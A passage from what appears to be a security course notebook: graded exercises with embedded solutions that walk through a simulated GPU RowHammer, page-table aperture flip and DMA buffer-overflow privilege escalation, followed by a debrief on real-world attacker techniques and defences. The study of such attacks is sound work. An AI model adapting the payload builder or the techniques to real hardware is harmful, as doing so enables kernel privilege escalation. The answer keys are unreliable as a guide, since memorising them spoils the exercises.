You may use `env.dram.read(row, offset, length)` to grab bytes, and
you'll need a fresh environment so the "before" snapshot is pristine.
"""
# %%
def find_flipped_bits(before: bytes, after: bytes) -> set[tuple[int, int]]:
    """Return {(byte_index, bit_position), ...} where before != after."""
    if "SOLUTION":
        flips: set[tuple[int, int]] = set()
        for i, (b, a) in enumerate(zip(before, after)):
            diff = b ^ a
            for bit in range(8):
                if (diff >> bit) & 1:
                    flips.add((i, bit))
        return flips
    else:
        # TODO: iterate over pairs of bytes, XOR them, and record each
        # differing bit as (byte_index, bit_position).
        return set()


fresh3 = make_environment()
pre = fresh3.dram.read(PTE_ROW, PTE_OFFSET_IN_ROW, PTE_BYTES)
while not fresh3.dram.has_flipped(PTE_ROW):
    fresh3.dram.hammer_once(PTE_ROW - 1, PTE_ROW + 1)
post = fresh3.dram.read(PTE_ROW, PTE_OFFSET_IN_ROW, PTE_BYTES)
print(f"Ex 7.3.11: flipped bits = {find_flipped_bits(pre, post)}")


@report
def test_find_flipped_bits(solution: Callable[[bytes, bytes], set]):
    fresh = make_environment()
    pre = fresh.dram.read(PTE_ROW, PTE_OFFSET_IN_ROW, PTE_BYTES)
    while not fresh.dram.has_flipped(PTE_ROW):
        fresh.dram.hammer_once(PTE_ROW - 1, PTE_ROW + 1)
    post = fresh.dram.read(PTE_ROW, PTE_OFFSET_IN_ROW, PTE_BYTES)
    flips = solution(pre, post)
    assert flips == {(0, APERTURE_BIT_POS)}, (
        f"expected exactly the aperture bit to flip, got {flips}"
    )
    # Sanity: identical byte strings → no flips.
    assert solution(b"\x00\x01\x02", b"\x00\x01\x02") == set(), (
        "identical bytes have no flipped bits"
    )
    # Sanity: two byte differences → two (or more) flips.
    assert len(solution(b"\x00\x00", b"\xff\xff")) == 16, (
        "two bytes that go from 0x00 to 0xff have 16 flipped bits"
    )
    print("  Exactly one flip, at the aperture bit, as templated!")


test_find_flipped_bits(find_flipped_bits)


# %%
"""
### Exercise 7.3.12 (Optional): Budget the hammer against the refresh window

> **Difficulty**: 1/5
> **Importance**: 3/5

Before hammering, you'd want to know: will we even finish the activations
inside the refresh window? Compute:

1. The minimum number of hammer *rounds* to cross the flip threshold.
   Each round hits both aggressors, so each round adds one activation
   per aggressor.
2. The simulated nanoseconds those rounds will cost. Each round costs
   `2 * ACTIVATE_PRECHARGE_NS`.
3. Whether that total time fits inside the refresh window.

Return a dict with keys `"rounds"`, `"total_ns"`, `"total_ms"`,
`"fits_refresh_window"`.
"""
# %%
def hammer_budget(threshold: int = HAMMER_THRESHOLD_ACTIVATIONS, tRC_ns: int = ACTIVATE_PRECHARGE_NS, refresh_ms: int = REFRESH_WINDOW_MS) -> dict:
    """Compute worst-case hammering cost."""
    if "SOLUTION":
        rounds = threshold  # one activation per aggressor per round
        total_ns = rounds * 2 * tRC_ns
        total_ms = total_ns / 1_000_000
        return {
            "rounds": rounds,
            "total_ns": total_ns,
            "total_ms": total_ms,
            "fits_refresh_window": total_ms < refresh_ms,
        }
    else:
        return {"rounds": 0, "total_ns": 0, "total_ms": 0.0, "fits_refresh_window": False}




budget = hammer_budget()
print(
    f"Ex 7.3.12: {budget['rounds']:,} rounds × {2 * ACTIVATE_PRECHARGE_NS} ns "
    f"= {budget['total_ms']:.2f} ms "
    f"(fits 64ms window: {budget['fits_refresh_window']})"
)


@report
def test_hammer_budget(solution: Callable[..., dict]):
    res = solution()
    assert res["rounds"] == HAMMER_THRESHOLD_ACTIVATIONS, (
        f"expected {HAMMER_THRESHOLD_ACTIVATIONS} rounds, got {res['rounds']}"
    )
    expected_ns = HAMMER_THRESHOLD_ACTIVATIONS * 2 * ACTIVATE_PRECHARGE_NS
    assert res["total_ns"] == expected_ns, (
        f"expected total_ns={expected_ns}, got {res['total_ns']}"
    )
    assert abs(res["total_ms"] - expected_ns / 1_000_000) < 1e-9, (
        f"total_ms should be total_ns / 1e6, got {res['total_ms']}"
    )
    assert res["fits_refresh_window"] is True, (
        f"with these parameters the budget should fit {REFRESH_WINDOW_MS} ms, "
        f"got fits_refresh_window={res['fits_refresh_window']}"
    )
    # Sanity: with a 1-ms refresh window it must NOT fit.
    tight = solution(refresh_ms=1)
    assert tight["fits_refresh_window"] is False, (
        "fits_refresh_window must respect the refresh_ms parameter"
    )
    print("  Budget arithmetic correct!")


test_hammer_budget(hammer_budget)

# %%
"""
### Exercise 7.3.13 (Optional): Maximum hammer rounds inside the window

> **Difficulty**: 1/5
> **Importance**: 3/5

Flip the budget question around: given the refresh window, how *many*
rounds could the attacker fit at most? Compare it to
`HAMMER_THRESHOLD_ACTIVATIONS`: how comfortably do we fit?
"""
# %%
def max_rounds_in_window(refresh_ms: int = REFRESH_WINDOW_MS, tRC_ns: int = ACTIVATE_PRECHARGE_NS) -> int:
    """Maximum rounds that fit in refresh window."""
    if "SOLUTION":
        per_round = 2 * tRC_ns
        budget_ns = refresh_ms * 1_000_000
        return budget_ns // per_round
    else:
        return 0


max_rounds = max_rounds_in_window()
headroom = max_rounds / HAMMER_THRESHOLD_ACTIVATIONS
print(
    f"Ex 7.3.13: up to {max_rounds:,} rounds fit in {REFRESH_WINDOW_MS} ms "
    f"→ {headroom:.1f}× threshold headroom"
)


@report
def test_max_rounds_in_window(solution: Callable[..., int]):
    got = solution()
    expected = (REFRESH_WINDOW_MS * 1_000_000) // (2 * ACTIVATE_PRECHARGE_NS)
    assert got == expected, f"expected {expected}, got {got}"
    # With a 1ms window the budget must shrink by ~64×.
    short = solution(refresh_ms=1)
    assert short == 1_000_000 // (2 * ACTIVATE_PRECHARGE_NS), (
        f"parameterised window ignored, got {short}"
    )
    # Headroom must be > 1× or the lab wouldn't work.
    assert got > HAMMER_THRESHOLD_ACTIVATIONS, (
        f"budget {got} must exceed threshold {HAMMER_THRESHOLD_ACTIVATIONS}"
    )
    print("  Budget arithmetic and parameterisation both correct!")


test_max_rounds_in_window(max_rounds_in_window)


# %%
"""
### Exercise 7.3.14 (Optional): The IOMMU blocks what it promises to block

> **Difficulty**: 2/5
> **Importance**: 4/5

Prove the IOMMU is doing its job: it *does* block writes to physical
pages it has not mapped for the GPU. Use `env.iommu.validate(page, offset,
length)` to confirm:

1. Writes to `env.driver_page` at offset 0 with length `PAGE_SIZE` are
   allowed.
2. Writes to `env.driver_page` at offset 0 with length `PAGE_SIZE + 1`
   are rejected (cross a page boundary).
3. Writes to a *different* `DriverPage` instance are rejected (not
   mapped).

Return what `validate` says for each of the three writes (`True` = allowed)
as a dict with the keys `"intra_page_ok"`, `"overflow_page"` and
`"other_page"`.
"""
# %%
def probe_iommu(env: Environment) -> dict:
    """Probe IOMMU enforcement."""
    if "SOLUTION":
        from gpubreach_sim.dma import DriverPage
        return {
            "intra_page_ok": env.iommu.validate(env.driver_page, 0, PAGE_SIZE),
            "overflow_page": env.iommu.validate(env.driver_page, 0, PAGE_SIZE + 1),
            "other_page": env.iommu.validate(DriverPage(), 0, 64),
        }
    else:
        return {"intra_page_ok": None, "overflow_page": None, "other_page": None}


probe = probe_iommu(env)
print(f"Ex 7.3.14: IOMMU probe = {probe}")


@report
def test_probe_iommu(solution: Callable[[Environment], dict]):
    # Use a fresh environment so the test does not depend on a module-level
    # ``env`` that the answer file may or may not still have around.
    fresh = make_environment()
    got = solution(fresh)
    assert got["intra_page_ok"] is True, (
        "intra_page_ok must be validate's answer for a full-page write to the "
        f"driver page (True = allowed), got {got['intra_page_ok']}"
    )
    assert got["overflow_page"] is False, (
        "overflow_page must be validate's answer for a write that crosses the page "
        f"boundary (False = rejected), got {got['overflow_page']}"
    )
    assert got["other_page"] is False, (
        "other_page must be validate's answer for a write to another page "
        f"(False = rejected), got {got['other_page']}"
    )
    print("  IOMMU enforces what it promises, and no more!")


test_probe_iommu(probe_iommu)

# %%
"""
### Exercise 7.3.15 (Optional): Measure the OOB overflow precisely

> **Difficulty**: 2/5
> **Importance**: 3/5

Given a DMA payload length, how many bytes overflow past the driver
buffer into adjacent kernel memory? Return 0 if no overflow.
"""
# %%
def overflow_bytes(payload_len: int) -> int:
    """Bytes that overflow past DRIVER_BUFFER_SIZE."""
    if "SOLUTION":
        return max(0, payload_len - DRIVER_BUFFER_SIZE)
    else:
        return 0


for n in [0, DRIVER_BUFFER_SIZE - 1, DRIVER_BUFFER_SIZE, DRIVER_BUFFER_SIZE + 4]:
    print(f"Ex 7.3.15: payload {n}B → overflow {overflow_bytes(n)}B")


@report
def test_overflow_bytes(solution: Callable[[int], int]):
    size = DRIVER_BUFFER_SIZE
    for n, expected in [(0, 0), (size - 1, 0), (size, 0), (size + 4, 4), (size + 100, 100)]:
        got = solution(n)
        assert got == expected, f"payload of {n} bytes: expected {expected} bytes of overflow, got {got}"
    print("  Overflow arithmetic correct!")


test_overflow_bytes(overflow_bytes)
# %%
"""
### Exercise 7.3.16 (Optional): A payload for any offset

> **Difficulty**: 2/5
> **Importance**: 3/5

The payload in Exercise 7.3.8 works because `euid` sits directly behind the
driver buffer. What if it sat further into the page? Write a payload
builder that takes the offset as a parameter.

The new signature:
`craft_precise_payload(cred_offset_in_page: int, new_euid: int) → bytes`

The payload should have length `cred_offset_in_page + 4` so that the last
4 bytes land exactly at `cred_offset_in_page` inside the driver page
when the driver copies starting at `DRIVER_BUFFER_OFFSET = 0`.
"""
# %%
def craft_precise_payload(cred_offset_in_page: int, new_euid: int) -> bytes:
    """Precise payload targeting specific offset."""
    if "SOLUTION":
        assert cred_offset_in_page >= DRIVER_BUFFER_SIZE
        return b"A" * cred_offset_in_page + new_euid.to_bytes(4, "little")
    else:
        return b""



tight = craft_precise_payload(CRED_OFFSET, 0)
print(f"Ex 7.3.16: precise payload is {len(tight)} bytes")


@report
def test_craft_precise_payload(solution: Callable[[int, int], bytes]):
    # Using the simulator's real CRED_OFFSET must escalate.
    fresh = make_environment()
    v = fresh.dram.flip_location[0]
    while not fresh.dram.has_flipped(v):
        fresh.dram.hammer_once(v - 1, v + 1)
    fresh.page_table.sync_from_dram(fresh.dram)
    p = solution(CRED_OFFSET, 0)
    assert len(p) == CRED_OFFSET + 4, (
        f"expected {CRED_OFFSET + 4} bytes, got {len(p)}"
    )
    perform_gpu_dma(
        p,
        VICTIM_GPU_VADDR,
        fresh.page_table,
        fresh.iommu,
        fresh.dram,
        fresh.driver_page,
    )
    assert fresh.kernel_cred.is_root(), (
        "payload should have landed euid=0 at CRED_OFFSET"
    )
    # And it should respect other offsets and non-zero euids, too.
    p2 = solution(200, 1337)
    assert len(p2) == 204, f"offset 200: expected 204 bytes, got {len(p2)}"
    assert int.from_bytes(p2[-4:], "little") == 1337, (
        f"last 4 bytes should encode euid=1337 little-endian, got {p2[-4:].hex()}"
    )
    print("  Precise payload placement correct!")


test_craft_precise_payload(craft_precise_payload)

# %%
# """
# ## Phase 4: Debrief (15 min discussion)

# Discuss the following with your partner and then with a TA. These
# questions connect the lab numbers back to real-world attack economics.

# <details>
# <summary><b>Question 4.1:</b> In the lab we saw a flip land in ~20ms against a 64ms window, comfortable headroom. What about the real world?</summary>

# In the GPUHammer paper, on an RTX 3080 the authors measured ~9ms to the
# first flip on double-sided patterns against tREFW ≈ 32ms, about a 3×
# safety margin. On A100s the margin is smaller (and ECC complicates
# things) but still positive. Mitigations that multiply the refresh rate
# by 2× eat bandwidth and do not close the gap; mitigations like pTRR
# (probabilistic Target Row Refresh) have been shown to be bypassable with
# more careful activation patterns.

# The headroom is *shrinking* with each process node because cells are
# smaller → leak faster → lower activation threshold, while tREFW barely
# changes. The trend line is against the defender.
# </details>


# <details>
# <summary><b>Question 4.2:</b> Why is the IOMMU, which we all rely on for DMA isolation, not the right tool here?</summary>

# Page granularity. The IOMMU's abstraction is "may device X touch
# physical page P?", which is the right abstraction for malicious or buggy
# devices writing to unrelated memory. It is the wrong abstraction for a
# bug-within-a-mapped-page, because software (the driver) subdivides the
# page into objects and owns the sub-page bounds. Moving the cred struct
# out of that page (SLAB hardening, per-cred page allocations) is the
# correct structural mitigation; IOMMU tweaks are not.
# </details>

# <details>
# <summary><b>Question 4.3:</b> How would a real attacker find the target PTE row from an unprivileged process?</summary>

# They combine several techniques:

# * **Templating**: run an offline characterisation of the target GPU in a
#   CI environment or on their own hardware to build a map of "these
#   (row, column, bit) locations flip reliably under this hammer pattern."
#   In GPUHammer the template is sold as a probability distribution over
#   bit flips per sub-page, good enough to find PTEs with the desired
#   aperture-bit alignment.
# * **Memory massaging**: spray GPU allocations with controlled page
#   tables via CUDA, OpenGL, or Vulkan, until a PT page lands in a row
#   the template says is flippable. This is statistical but typically
#   reliable within a few seconds on an idle GPU.
# * **Side-channel row identification**: on some GPUs, DRAM access
#   patterns leak via timing (row-buffer hits vs misses). An unprivileged
#   kernel can measure this to learn which virtual pages are co-located
#   in the same DRAM row.
# * **Information-leak primitives in the driver**: many GPU drivers
#   historically expose uninitialised VRAM or residual memory through
#   compute shaders, which lets the attacker read PTE bits directly.

# Defence-in-depth: isolate tenant GPUs, use MIG on NVIDIA, or put the
# sensitive workload inside a Confidential VM with a signed GPU partition.
# </details>
# """

# %%

# %%
"""
## GPUBreach Summary

You implemented an end-to-end GPUBreach-style attack chain:

1. **RowHammer** - Flipped a GPU DRAM bit within the refresh window
2. **Aperture corruption** - Redirected GPU virtual address from VRAM to system memory
3. **Sub-page isolation failure** - Abused an out-of-bounds write within a legitimately mapped IOMMU page
4. **Privilege escalation** - Overwrote kernel credentials via buffer overflow

### Key Takeaways

- RowHammer is practical against GPU memory with comfortable timing margins
- Single bit flips in page table entries change memory access semantics
- IOMMU operates at page granularity, not sub-page buffer boundaries
- Defense requires structural changes, such as SLAB hardening and GPU isolation. Faster refresh and ECC only slow the attacker down

### Further Reading

- [GPUHammer: RowHammer Attacks on GPU Memories are Practical](https://gpuhammer.com/)
- [GPUBreach: Privilege Escalation Attacks on GPUs using Rowhammer](https://gpubreach.ca/)
- [GPUThor: Amplifying Rowhammer Attacks via Non-Uniform Patterns to Exploit ECC-Protected GPUs](https://gputhor.com/)
- [Flipping Bits in Memory Without Accessing Them](https://onurmutlu.org/pub/dram-row-hammer_isca14.pdf)
- [Exploiting the DRAM rowhammer bug to gain kernel privileges](https://googleprojectzero.blogspot.com/2015/03/exploiting-dram-rowhammer-bug-to-gain.html)

---
"""
